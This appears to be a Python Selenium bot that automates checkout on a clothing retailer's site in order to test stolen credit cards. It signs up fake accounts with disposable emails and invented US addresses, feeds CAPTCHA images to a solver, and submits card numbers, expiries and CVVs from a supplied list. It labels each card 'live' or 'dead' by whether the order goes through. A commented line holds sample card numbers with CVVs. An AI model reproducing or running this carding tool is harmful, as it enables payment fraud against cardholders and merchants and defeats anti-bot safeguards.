import selenium
import random
import string
import time
from faker import Faker
from selenium import webdriver
from selenium.webdriver.common.action_chains import ActionChains
from selenium.webdriver import ActionChains
from selenium.webdriver.support.select import Select
from selenium.webdriver.common.keys import Keys
from selenium.common.exceptions import NoSuchElementException
from random import seed
from random import randint
from time import sleep
from captche import imagencaptche
from captche import estadocc
from captche import updatecc
import sys, json, time

global data
num=0
cont=0
correo=""
captche=""
opt=""
clave=""
correo=""
producto=""
fake = Faker(['en-US', 'en_US', 'en_US', 'en-US'])
first_name=fake.first_name()
last_name=fake.last_name()
city=fake.city()
street_address=fake.street_address()
state=fake.state()
zipcode=fake.zipcode()
phone_number=fake.phone_number()

def click_xpath(driver,elemet):
    driver.find_element_by_xpath(elemet).click()

def click_id(driver,elemet):
    driver.find_element_by_id(elemet).click()
    

def submit_xpath(driver,elemet):
    driver.find_element_by_xpath(elemet).submit()

def submit_id(driver,elemet):
    driver.find_element_by_id(elemet).submit()

def submit_name(driver,elemet):
    driver.find_element_by_name(elemet).submit()

def send_keys_xpath(driver,elemt,keys):
    driver.find_element_by_xpath(elemt).send_keys(keys)

def send_keys_id(driver,elemt,keys):
    driver.find_element_by_id(elemt).send_keys(keys)

def get_random_string(length):
    letters = string.ascii_lowercase
    result_str = ''.join(random.choice(letters) for i in range(length))
    return result_str

def randomnumber(inicio,fin):
    for _ in range(fin):
        value = randint(inicio, fin)
        return value

def iselementpresent(driver,by):
    try:
        sleep(1)
        driver.find_element_by_xpath(by);
        return True
    except NoSuchElementException:
        return False

def iselementpresent_css(driver,by):
    try:
        sleep(1)
        driver.find_element_by_css_selector(by);
        return True
    except NoSuchElementException:
        return False

def iselementpresent_id(driver,by):
    try:
        sleep(1)
        driver.find_element_by_id(by);
        return True
    except NoSuchElementException:
        return False

def elementdisplayed(driver,elemet):
    if driver.find_element_by_xpath(elemet).is_displayed():
        return True
    else:
        return False
def elementdisplayed_id(driver,elemet):
    if driver.find_element_by_id(elemet).is_displayed():
        return True
    else:
        return False
def elementdisplayed_css(driver,elemet):
    if driver.find_element_by_css_selector(elemet).is_displayed():
        return True
    else:
        return False
    

def tiempoelemento(driver,by):
    elemento=""
    tiempo=0
    while elemento=="":

        if tiempo<=30:
            if iselementpresent(driver,by):
                if driver.find_element_by_xpath(by).is_displayed():
                    elemento="ok"
        else:
            elemento="Error"
            
        tiempo=tiempo+1
    
    if elemento!="Error":
        return True
    else:
        return False

def tiempoelemento_shop(driver,by):
    elemento=""
    tiempo=0
    while elemento=="":
        try:
            driver.execute_script("document.querySelector('#email-signup-widget-container').remove();")
            sleep(0.2)
        except Exception:
            print("restart")

        if tiempo<=30:
            if iselementpresent(driver,by):
                if driver.find_element_by_xpath(by).is_displayed():
                    elemento="ok"
        else:
            elemento="Error"
            
        tiempo=tiempo+1
    
    if elemento!="Error":
        return True
    else:
        return False

def tiempoelemento_id(driver,by):
    elemento=""
    tiempo=0
    while elemento=="":
        if tiempo<=30:
            if iselementpresent_id(driver,by):
                if driver.find_element_by_id(by).is_displayed():
                    elemento="ok"
        else:
            elemento="Error"
        tiempo=tiempo+1
    
    if elemento!="Error":
        return True
    else:
        return False

def restart(driver):
     global cont
     cont=1
     driver.close()
     driver.quit()
     sleep(1)
     if num<len(data):
         load()

     

def sum():
    global num
    global cont
    num+=1
    cont+=1

def sumNum():
    global num
    num+=1

def getemail(driver):
    try:
        global correo
        driver.execute_script("window.open();")
        driver.switch_to.window(driver.window_handles[1])
        sleep(0.3)
        driver.get("https://www.abandonmail.com/es")
        sleep(3)
        if(tiempoelemento(driver,"//*[@id='randombtn']")):
            click_xpath(driver,"//*[@id='randombtn']")
            sleep(1)
        else:
            restart(driver)
        if(tiempoelemento(driver,"//*[@id='emailtouse']")):
            correo = driver.find_element_by_xpath("//*[@id='emailtouse']").get_attribute("value")
            sleep(1)
        else:
            restart(driver)
        sleep(3)
        driver.switch_to.window(driver.window_handles[0])
        return correo
    except Exception as ex:
        print("EMAIL "+str(ex))
    


def datosusurio(driver):
    try:
        global captche
        global opt
        send_keys_id(driver,"ap_customer_name",first_name)
        sleep(0.8)
        send_keys_id(driver,"ap_email",correo)
        sleep(0.8)
        send_keys_id(driver,"ap_password","Ke"+clave)
        sleep(0.8)
        send_keys_id(driver,"ap_password_check","Ke"+clave)
        sleep(0.8)
        submit_id(driver,"continue")
        sleep(3)
        #captche
        if(iselementpresent(driver,"//*[@id='cvf-page-content']/div/div/div/div[2]/div/img")):
            captche=imagencaptche(driver.find_element_by_xpath("//*[@id='cvf-page-content']/div/div/div/div[2]/div/img").get_attribute("src"))
            sleep(0.5)
            send_keys_xpath(driver,"//*[@id='cvf-page-content']/div/div/div/form/div[2]/input",captche)
            sleep(1)
            submit_name(driver,"cvf_captcha_captcha_action")
            sleep(1)
        if(iselementpresent(driver,"//*[@id='cvf-page-content']/div/div/div/div[2]/div/img")):
            captche=imagencaptche(driver.find_element_by_xpath("//*[@id='cvf-page-content']/div/div/div/div[2]/div/img").get_attribute("src"))
            sleep(0.5)
            send_keys_xpath(driver,"//*[@id='cvf-page-content']/div/div/div/form/div[2]/input",captche)
            sleep(1)
            submit_name(driver,"cvf_captcha_captcha_action")
            sleep(1)
        if(iselementpresent(driver,"//*[@id='cvf-page-content']/div/div/div/div[2]/div/img")):
            captche=imagencaptche(driver.find_element_by_xpath("//*[@id='cvf-page-content']/div/div/div/div[2]/div/img").get_attribute("src"))
            sleep(0.5)
            send_keys_xpath(driver,"//*[@id='cvf-page-content']/div/div/div/form/div[2]/input",captche)
            sleep(1)
            submit_name(driver,"cvf_captcha_captcha_action")
            sleep(1)
        if(iselementpresent(driver,"//*[@id='cvf-page-content']/div/div/div/div[2]/div/img")):
            captche=imagencaptche(driver.find_element_by_xpath("//*[@id='cvf-page-content']/div/div/div/div[2]/div/img").get_attribute("src"))
            sleep(0.5)
            send_keys_xpath(driver,"//*[@id='cvf-page-content']/div/div/div/form/div[2]/input",captche)
            sleep(1)
            submit_name(driver,"cvf_captcha_captcha_action")
            sleep(1)
        #puzzle
        if(iselementpresent(driver,"//*[@id='cvf-page-content']/div/div/div/div[1]/span")):
            texto=driver.find_element_by_xpath("//*[@id='cvf-page-content']/div/div/div/div[1]/span").text
            if(texto.strip()=="Resuelve este puzle para que sepamos que eres una persona real" or texto.strip()=="Please solve this puzzle so we know you're a real person"):
                restart(driver)
        #codigo web
        if(iselementpresent(driver,"//*[@id='cvf-page-content']/div/div/div[1]/form/div[1]/div[1]/h1")):
            texto=driver.find_element_by_xpath("//*[@id='cvf-page-content']/div/div/div[1]/form/div[1]/div[1]/h1").text
            if(texto.strip()=="Verificar dirección de correo electrónico" or texto.strip()=="Verify email address"):
                sleep(1)
                driver.switch_to.window(driver.window_handles[1])
                sleep(0.5)
                if(tiempoelemento(driver,"//*[@id='refresh']")):
                    click_xpath(driver,"//*[@id='refresh']")
                    sleep(1)
                    if(tiempoelemento(driver,"//*[@id='inbox']/table/tbody/tr")):
                        click_xpath(driver,"//*[@id='inbox']/table/tbody/tr")
                        sleep(1)
                        if(tiempoelemento(driver,"//*[@id='message-frame']")):
                            driver.switch_to.frame(driver.find_element_by_xpath("//*[@id='message-frame']"))
                            sleep(1)
                            if(iselementpresent(driver,"//*[@id='verificationMsg']/p[2]")):
                                opt=driver.find_element_by_xpath("//*[@id='verificationMsg']/p[2]").text
                                sleep(2)
                                driver.switch_to.window(driver.window_handles[0])
                                sleep(1)
                                driver.switch_to.parent_frame()
                                sleep(1)
                                send_keys_xpath(driver,"//*[@id='cvf-page-content']/div/div/div[1]/form/div[2]/input",opt)
                                submit_xpath(driver,"/html/body/div[1]/div[2]/div/div/div/div/div/div[1]/form/div[4]/span/span/input")
                                sleep(1)
                            else:
                                restart(driver)

                        else:
                            restart(driver)
                    else:
                        restart(driver)
                else:
                    restart(driver)
        if(tiempoelemento_id(driver,"select-birthday-month")):
            edad(driver)
        else:
            restart(driver)
    except Exception as ex:
        # print("DATOS USUARIO "+str(ex))
        # sleep(500)
        restart(driver)

        
    

def edad(driver):
    try:
        sleep(1)
        selectmonh = Select(driver.find_element_by_id("select-birthday-month"))
        selectmonh.select_by_value(str(randomnumber(1,10)))
        sleep(0.8)
        selectdate = Select(driver.find_element_by_id("select-birthday-date"))
        selectdate.select_by_visible_text(str(randomnumber(1,20)))
        sleep(2)
        if(iselementpresent_id(driver,"post-reg-submit")):
            sleep(2)
            click_id(driver,"post-reg-submit")
        else:
            restart(driver)
        if(tiempoelemento_id(driver,"lastName")):
            datosfake(driver)
        else:
            restart(driver)
        
    except Exception as ex:
        #print("edad "+str(ex))
        restart(driver)
    

def datosfake(driver):
    try:
        send_keys_id(driver,"lastName",last_name)  
        sleep(1)
        send_keys_id(driver,"addressLine1",street_address) 
        sleep(1) 
        selectcountry = Select(driver.find_element_by_id("addressCountryCode"))
        selectcountry.select_by_value("US")
        sleep(1)
        send_keys_id(driver,"city","NEW YORK") 
        sleep(1)
        selectstate = Select(driver.find_element_by_id("addressState"))
        selectstate.select_by_value("NY") 
        sleep(1)
        send_keys_id(driver,"postalCode","10001")  
        sleep(1)
        send_keys_id(driver,"phoneNumber","213254"+str(randomnumber(1000,9999))+"")  
        sleep(2)
        click_id(driver,"indDefault")
        sleep(2)
        click_id(driver,"save")
        sleep(5)
        if tiempoelemento(driver,"//input[contains(@data-at,'continueToPaymentOptions')]"):
            click_xpath(driver,"//input[contains(@data-at,'continueToPaymentOptions')]")
        else:
            restart(driver)
        sleep(2)
        if(tiempoelemento_id(driver,"ccnumber")):
            pagar(driver)
        else:
            restart(driver)
    except Exception as ex:
        # print("DATOS FAKE "+str(ex))
        # sleep(100)
        restart(driver)
    

def selectproducto(driver):

    try:
        sleep(2)
        if(iselementpresent(driver,"//*[@id='sizeList']/div")):
            click_xpath(driver,"//*[@id='sizeList']/div")
            sleep(1)
        if(iselementpresent(driver,"//*[@id='sizeList']/div[1]")):
            click_xpath(driver,"//*[@id='sizeList']/div[1]")
            sleep(1)

        if(tiempoelemento(driver,"/html[1]/body[1]/div[12]/div[1]/div[1]/div[1]/div[1]/div[1]/div[1]/div[3]/div[3]/button[1]/span[1]")):
            sleep(1)
            click_xpath(driver,"/html[1]/body[1]/div[12]/div[1]/div[1]/div[1]/div[1]/div[1]/div[1]/div[3]/div[3]/button[1]/span[1]")
        else:

            restart(driver)
        
        sleep(3)

        if(tiempoelemento(driver,"//button[@class='pdp-button  '][contains(.,'Checkout')]")):
            click_xpath(driver,"//button[@class='pdp-button  '][contains(.,'Checkout')]")
        else:
            restart(driver)
        sleep(2)
        if(tiempoelemento(driver,"//a[@id='checkoutButtonPrimary']")):
            click_xpath(driver,"//a[@id='checkoutButtonPrimary']")
            sleep(3)
        else:
            restart(driver)

        if(tiempoelemento_id(driver,"createAccountSubmit")):
            click_id(driver,"createAccountSubmit")
            sleep(2)
        else:
            restart(driver)

        getemail(driver)

        if(tiempoelemento_id(driver,"ap_customer_name")):
            datosusurio(driver)
        else:
            restart(driver)
    except Exception as ex:
        #print(str(ex))
        restart(driver)
    



def load():
    #print("inicio")
    
    global clave
    global producto
    contcc=0
    while contcc==0:
        resp=estadocc(data[num])
        if(resp==False):
            sumNum()
        else:
            contcc=1

    if num>=len(data):
        sys.exit(1)
    options = webdriver.ChromeOptions()
    options.add_argument("--window-size=1920,1080")
    options.add_argument("--blink-settings=imagesEnabled=false")
    options.add_argument("--incognito")
    options.add_argument("--disable-gpu")
    #options.add_argument("--headless")
    options.add_argument("--disable-infobars")
    options.add_argument("--no-sandbox")
    options.add_argument("--disable-dev-shm-usage")
    #options.set_headless()
    driver = webdriver.Chrome(options=options)
    driver.get("https://www.shopbop.com/jewelry-accessories/br/v=1/13539.htm")
    sleep(5)
    try:
        driver.execute_script("document.querySelector('#email-signup-widget-container').remove();")
        sleep(2)
    except Exception:
        print("restart")
    sleep(5)
    try:
        driver.execute_script("document.querySelector('#email-signup-widget-container').remove();")
        sleep(0.2)
    except Exception:
        print("restart")
    
    #correo="joseffernandez3"+get_random_string(5)+"@gmail.com"
    clave=get_random_string(10)

    try:
        driver.execute_script("document.querySelector('#sortBySelect').click();")
        sleep(2)
        click_id(driver,"sortBy.price")
        sleep(2)

    except Exception:
        print("restart")
    

    try:
        

        try:

            driver.execute_script("document.querySelector('#email-signup-widget-container').remove();")
            sleep(2)
        except Exception:
            print("restart")

        
        sleep(1)
        producto = str(randomnumber(1, 20))
        try:
            driver.execute_script("document.querySelector('#email-signup-widget-container').remove();")
            sleep(2)
        except Exception:
            print("restart")
        

        if(tiempoelemento_shop(driver,"/html/body/div[12]/div[1]/div[2]/div[3]/ul/li[" + producto + "]/div/a")):

            click_xpath(driver,"/html/body/div[12]/div[1]/div[2]/div[3]/ul/li[" + producto + "]/div/a")
            sleep(1)
            if(tiempoelemento(driver,"//*[@id='sizeList']/div")):
                selectproducto(driver)
            else:
                restart(driver)
        else:
            restart(driver)
    except Exception as ex:
        #print(str(ex))
        restart(driver)



def pagar(driver):
    try:
       #print("pagaaaar")
       contcc=0
       while contcc==0:
            resp=estadocc(data[num])
            if(resp==False):
                sumNum()
            else:
                contcc=1

       if num>=len(data):
            sys.exit(1)
               
       if num<len(data):
           if cont<3:
               datos = data[num].split('|')
               cc=datos[0]
               mes=datos[1]
               anio=datos[2]
               ccv=datos[3]
               send_keys_id(driver,"ccnumber",cc)
               sleep(1)
               selectmes = Select(driver.find_element_by_name("creditCardViewBean.expirationMonth"))
               sleep(1)
               selectmes.select_by_visible_text(str(int(mes)))
               sleep(1)
               selectanio = Select(driver.find_element_by_name("creditCardViewBean.expirationYear"))
               sleep(1)
               selectanio.select_by_visible_text(anio)
               click_id(driver,"continue")
               sleep(3)
               if(tiempoelemento_id(driver,"finalizeOrder")):
                   click_id(driver,"finalizeOrder")
               else:
                   restart(driver)
               sleep(1)


               if confirmar(driver):

                   updatecc(data[num],"live")
                   print("live "+str(data[num]))
                   sum()
                   restart(driver)
               else:
                   updatecc(data[num],"dead")
                   print("dead "+str(data[num]))
                   sum()
                   pagar(driver)
           else:
               restart(driver)
       else:
           sys.exit(1)

    except Exception as ex:
        # print("PAGAR "+str(ex))
        # sleep(100)
        restart(driver)


def confirmar(driver):
    try:
        estado = ""
        tiempo = 0

        while estado=="":
            if tiempo<30:
                if iselementpresent(driver,"//*[@id='confirm']/div[2]/div[1]"):
                    estado = "dead"
                
                if iselementpresent_css(driver,"#content > div.page-order-confirmation.margin-top"):
                    if(elementdisplayed_css(driver,"#content > div.page-order-confirmation.margin-top")):
                        estado = "live"
            else:
                estado = "error"
            tiempo=tiempo+1

        if estado=="dead":
            sleep(1)
            click_xpath(driver,"//*[@id='submitOrderForm']/div[1]/div/div[2]/div[1]/a")
            sleep(2)
            if(tiempoelemento_id(driver,"addCreditCardButton")):
                click_id(driver,"addCreditCardButton")
            else:
                restart(driver)
            sleep(1)
            if(tiempoelemento_id(driver,"ccnumber")):
                sleep(2)
                return False
            else:
                restart(driver)
                return False

        if estado=="live":
            return True

        if estado=="error":
            restart(driver)
            return False
    except Exception as ex:
        #print("CONFIRMAR "+str(ex))
        restart(driver)
        
    

try:
    data = (sys.argv[1])
    #data="[ 4168328963301630|01|2024|283 , 5523140001001057|01|2024|644 , 5111380100767442|06|2022|502 ]"
   
except:
    print ('ERROR')
    sys.exit(1)
data= (data.replace("[",""))
data= (data.replace("]",""))
data= (data.replace(" ",""))

data=data.split(",")
# for a in range(0,len(data)):
#     print(data[a])
#print(randomnumber(1,100))
load()









